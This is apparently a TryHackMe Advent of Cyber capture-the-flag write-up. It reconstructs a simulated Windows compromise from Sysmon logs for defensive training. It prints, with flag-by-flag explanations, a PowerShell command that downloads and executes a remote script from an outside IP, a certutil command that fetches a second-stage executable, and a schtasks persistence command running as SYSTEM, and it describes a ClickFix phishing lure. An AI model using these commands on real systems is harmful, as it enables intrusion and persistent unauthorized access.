# 🛠️ Day 18 – Living Off the Land (LOTL)

| | |
|---|---|
| **Category** | Windows Sysmon Logs / Living Off the Land |
| **Difficulty** | 🟢 Easy |
| **Platform** | TryHackMe – Advent of Cyber 2026 |
| **Status** | ✅ Completed |

---

## 📑 Table of Contents

1. [Introduction](#introduction)
2. [Task 1 – Understanding LOLBins](#task-1--understanding-lolbins)
3. [Task 2 – Investigating the Initial Execution](#task-2--investigating-the-initial-execution)
4. [Task 3 – Understanding the First-Stage Payload](#task-3--understanding-the-first-stage-payload)
5. [Task 4 – Downloading Files with LOLBins](#task-4--downloading-files-with-lolbins)
6. [Task 5 – Keeping Access Using LOLBins](#task-5--keeping-access-using-lolbins)
7. [Complete Attack Chain](#complete-attack-chain)
8. [Key Takeaways](#key-takeaways)
9. [Conclusion](#conclusion)

---

## Introduction

In this room, I investigated a simulated compromise of a Windows workstation named `WAREVILLE-DSKTP-007`, assigned to Marge Reeves.

The investigation focused on how the GET Bandits compromised a system without relying on traditional malware tools. Instead, they abused legitimate Windows utilities, commonly called **Living Off the Land Binaries (LOLBins)**.

> 💡 These tools are already available on Windows systems and have legitimate administrative purposes. However, attackers can abuse them to execute commands, download payloads, and establish persistence.

**The investigation covered three main stages:**

1. Initial execution through PowerShell.
2. Downloading a second-stage payload using `certutil.exe`.
3. Establishing persistence through a scheduled task using `schtasks.exe`.

---

## Task 1 – Understanding LOLBins

Before investigating the logs, I learned about LOLBins and the project that catalogs known Windows binaries and their documented abuse techniques.

The project is called **LOLBAS**, which stands for:

> **Living Off The Land Binaries, Scripts and Libraries.**

🔗 Website: [lolbas-project.github.io](https://lolbas-project.github.io/)

> 🎯 The main idea behind LOTL attacks is to abuse legitimate system utilities instead of introducing obvious malicious tools. This makes detection more difficult because the binaries themselves are not necessarily malicious. Their execution context, command-line arguments, parent processes, and behavior must be investigated.

---

## Task 2 – Investigating the Initial Execution

The attack began with a phishing email titled **"Winter Paid Leave Program"**.

The email directed the victim to a fake Wareville Paid Leave Claim Portal. The website displayed a fake CAPTCHA verification process.

> 🎣 This technique is known as **ClickFix**.

Instead of performing a real CAPTCHA verification, the malicious webpage used JavaScript to copy a PowerShell command to the victim's clipboard and instructed the user to execute it through the Windows Run dialog.

> 🚨 The victim was using an Administrator account, allowing the command to execute with elevated privileges.

### Investigating Sysmon Logs

The file `task3-logs.evtx` contained the relevant Sysmon events.

I focused on:

| Event ID | Description |
|---|---|
| **1 – Process Creation** | Records newly created processes, including their command lines and parent processes |
| **3 – Network Connection** | Records network connections initiated by processes |

The investigation revealed that `explorer.exe` launched `powershell.exe`.

The PowerShell command used Base64 encoding, so I decoded it using CyberChef:

1. From Base64.
2. Decode Text using UTF-16LE (1200).

**Decoded command:**

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

The defanged URL corresponds to:

```text
http://179.197.236.7/update.ps1
```

### Understanding the Command

| Element | Explanation |
|---|---|
| `IEX` | Alias for `Invoke-Expression` |
| `New-Object Net.WebClient` | Creates a .NET WebClient object |
| `DownloadString()` | Retrieves the remote script as text |
| `IEX` (second use) | Executes the retrieved PowerShell code |

> 💡 This technique allows an attacker to download and execute a script directly in memory rather than necessarily saving it as a file first.

The network activity was also supported by Sysmon Event ID 3.

### ✅ Answers

| # | Question | Answer |
|---|---|---|
| 1 | Parent process of PowerShell | `explorer.exe` |
| 2 | Downloaded script URL | `http://179.197.236.7/update.ps1` |
| 3 | PowerShell execution command | `IEX` |

---

## Task 3 – Understanding the First-Stage Payload

The downloaded `update.ps1` script was responsible for retrieving another executable.

> This introduced the next stage of the attack: downloading a second-stage payload using a legitimate Windows utility.

The attacker used `certutil.exe`.

---

## Task 4 – Downloading Files with LOLBins

### Investigating Sysmon Logs

I opened `task4-logs.evtx` and filtered the events by **Event ID 1 (Process Creation)**.

I searched for the execution of `certutil.exe` and inspected its command line through:

```text
Event Properties → Details → Friendly View → CommandLine
```

**Command found:**

```cmd
"C:\Windows\system32\certutil.exe" -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe
```

![Task 4 - Sysmon Event ID 1 command line showing certutil.exe downloading stage2.exe](./command_line_event_one.png)

### Understanding the Command

| Component | Explanation |
|---|---|
| `certutil.exe` | Legitimate Windows certificate management utility |
| `-urlcache` | Uses the URL cache functionality |
| `-split` | Enables retrieval of data in separate segments |
| `-f` | Forces retrieval |
| `http://179.197.236.7/stage2.exe` | Remote URL hosting the executable |
| `C:\Windows\stage2.exe` | Local destination of the downloaded file |

> ⚠️ The attacker abused `certutil.exe` to retrieve an executable from a remote server and save it locally. Although `certutil.exe` is a legitimate Windows utility, its ability to retrieve remote content makes it useful to attackers who want to avoid introducing additional downloading tools.

### ✅ Answers

| # | Question | Answer |
|---|---|---|
| 1 | Abused certutil flag combination | `-urlcache -split -f` |
| 2 | Download destination | `C:\Windows\stage2.exe` |

---

## Task 5 – Keeping Access Using LOLBins

After downloading `stage2.exe`, the attackers needed a way to maintain access to the compromised machine.

> 🔒 This is known as **persistence**. Persistence allows an attacker to maintain execution across events such as system reboots or user logons.

### Investigating the Scheduled Task

I opened `task5-logs.evtx` from the Desktop and filtered the logs by **Event ID 1 (Process Creation)**.

I searched for the process responsible for creating the scheduled task and inspected its `CommandLine` field.

**Command identified:**

```cmd
"C:\Windows\system32\schtasks.exe" /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f
```

![Task 5 - Sysmon Event ID 1 command line showing scheduled task creation](./task_five_command_line.png)

### Understanding the Command

| Component | Explanation |
|---|---|
| `schtasks.exe` | Native Windows utility for managing scheduled tasks |
| `/create` | Creates a new scheduled task |
| `/sc onlogon` | Triggers the task whenever a user logs on |
| `/tn WindowsUpdateCheck` | Names the task `WindowsUpdateCheck` |
| `/tr C:\Windows\stage2.exe` | Specifies the executable to run |
| `/ru SYSTEM` | Configures the task to run under the SYSTEM account |
| `/f` | Forces task creation without a confirmation prompt |

> 🎭 The attacker created a scheduled task named `WindowsUpdateCheck`, making it resemble a legitimate Windows update-related task.

The task was configured to execute:

```text
C:\Windows\stage2.exe
```

whenever a user logged on.

> 🚨 The `/ru SYSTEM` argument specifies that the task runs under the SYSTEM account, a highly privileged Windows security context. This allows the payload to execute with SYSTEM privileges when the scheduled task is triggered.

### ✅ Answers

| # | Question | Answer |
|---|---|---|
| 1 | Native Windows utility used to establish persistence | `schtasks.exe` |
| 2 | User context used by the scheduled task | `SYSTEM` |

---

## Complete Attack Chain

The investigation revealed the following sequence:

```mermaid
flowchart TD
    A["Phishing email<br/>Winter Paid Leave Program"] --> B["ClickFix<br/>Fake CAPTCHA"]
    B --> C["explorer.exe launches<br/>powershell.exe (encoded cmd)"]
    C --> D["IEX + DownloadString<br/>Retrieves update.ps1"]
    D --> E["certutil.exe<br/>Downloads stage2.exe"]
    E --> F["schtasks.exe<br/>Creates WindowsUpdateCheck"]
    F --> G["stage2.exe runs at logon<br/>as SYSTEM"]
```

| # | Stage | Description |
|---|---|---|
| 1 | 📧 **Phishing** | The victim received a fake Winter Paid Leave Program email |
| 2 | 🎣 **ClickFix** | The fake CAPTCHA tricked the victim into executing a copied PowerShell command |
| 3 | ⚙️ **Initial execution** | `explorer.exe` launched PowerShell with an encoded command |
| 4 | 📥 **First-stage download** | PowerShell used `IEX` and `DownloadString()` to retrieve `update.ps1` from the attacker's server |
| 5 | 📥 **Second-stage download** | The script abused `certutil.exe` to download `stage2.exe` into `C:\Windows\` |
| 6 | 🔒 **Persistence** | The attacker used `schtasks.exe` to register a scheduled task named `WindowsUpdateCheck` |
| 7 | ▶️ **Automatic execution** | The scheduled task was configured to launch `stage2.exe` at user logon under the SYSTEM account |

---

## Key Takeaways

### 1. Legitimate Tools Can Be Abused

Windows utilities such as PowerShell, `certutil.exe`, and `schtasks.exe` have legitimate administrative purposes.

> Their presence alone does not indicate malicious activity. Security analysts must investigate **how** and **why** they are being used.

### 2. Process Creation Logs Are Valuable

Sysmon Event ID 1 provides important information, including:

- 📁 Executable path
- ⌨️ Command-line arguments
- 👪 Parent process
- 🕒 Process creation details

> These fields help analysts identify suspicious execution patterns.

### 3. Network Activity Helps Reconstruct an Attack

Sysmon Event ID 3 helps identify connections initiated by suspicious processes.

> In this investigation, it helped connect the initial PowerShell execution to the attacker's remote infrastructure.

### 4. Persistence Is an Important Part of an Attack

Scheduled tasks are common administrative mechanisms, but attackers can abuse them to execute payloads automatically.

> Task names, execution triggers, executable paths, and user contexts are important investigation points.

### 5. Detection Should Focus on Behavior

Blocking every legitimate Windows utility is impractical.

> Instead, defenders should monitor suspicious command-line arguments, unusual parent-child process relationships, unexpected network connections, and unauthorized scheduled tasks.

---

## Conclusion

This investigation demonstrated how the GET Bandits used legitimate Windows utilities to compromise a workstation and establish persistence without relying on obviously malicious tools.

By correlating Sysmon process creation and network activity, I reconstructed the attack from the initial ClickFix execution to the deployment of a second-stage payload and the creation of a persistent scheduled task.

> 💡 **The main lesson:** legitimate system utilities can become powerful attack tools when abused, making behavioral monitoring and log analysis essential for effective threat detection.

---

*Writeup by Soulaimane (putbullet) – Advent of Cyber 2026.*
